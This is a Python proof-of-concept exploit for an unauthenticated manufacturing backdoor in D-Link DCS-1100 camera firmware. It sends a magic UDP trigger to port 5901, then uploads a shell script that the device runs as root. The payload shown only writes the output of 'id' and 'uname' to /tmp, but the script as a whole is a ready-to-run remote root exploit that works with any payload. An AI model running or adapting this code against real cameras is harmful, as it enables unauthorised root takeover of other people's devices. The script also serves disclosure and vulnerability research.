#!/usr/bin/env python3
"""
D-Link DCS-1100 Rev.A firmware 1.08.8707 - unauthenticated manufacturing backdoor (CWE-912).

The daemon /sbin/mfg_search (started at boot, UDP/TCP port 5901) accepts an
"ALPHA-MFG-TEST" datagram with command 2, then accepts a file over TCP and
executes it as root if it contains the literals "mfg_pl1029cam" and "sn00py".

This PoC is non-destructive: the uploaded payload only writes /tmp/mfg_pwned
with the output of `id`.

Usage:  python3 poc.py <camera-ip> [timeout-seconds]
"""
import socket
import struct
import sys
import time

PORT = 5901
MAGIC = b"ALPHA-MFG-TEST\x00"
CMD_BOOT_MFG = 2

PAYLOAD = b"""#!/bin/sh
# mfg_pl1029cam sn00py
id > /tmp/mfg_pwned
uname -a >> /tmp/mfg_pwned
"""


def main():
    if len(sys.argv) < 2:
        print(__doc__)
        return 1
    target = sys.argv[1]
    wait = float(sys.argv[2]) if len(sys.argv) > 2 else 5.0

    # 1) UDP trigger: magic + command 2 + payload size
    pkt = bytearray(64)
    pkt[0:len(MAGIC)] = MAGIC
    struct.pack_into("<I", pkt, 16, CMD_BOOT_MFG)
    struct.pack_into("<I", pkt, 20, len(PAYLOAD))
    u = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    u.settimeout(wait)
    u.sendto(bytes(pkt), (target, PORT))
    try:
        reply, _ = u.recvfrom(64)
        print("[+] UDP status reply: %r" % reply[:24])
    except socket.timeout:
        print("[-] no UDP reply (daemon not running? window expired?)")
        return 2
    finally:
        u.close()

    # 2) TCP upload of the payload
    time.sleep(0.5)
    t = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    t.settimeout(wait)
    try:
        t.connect((target, PORT))
        t.sendall(PAYLOAD)
        t.shutdown(socket.SHUT_WR)
        print("[+] uploaded %d bytes; the daemon executes /tmp/mfg_pl1029cam as root" % len(PAYLOAD))
    except OSError as e:
        print("[-] TCP upload failed: %s" % e)
        return 3
    finally:
        t.close()

    print("[i] check /tmp/mfg_pwned on the device (it should contain uid=0 gid=0)")
    return 0


if __name__ == "__main__":
    sys.exit(main())
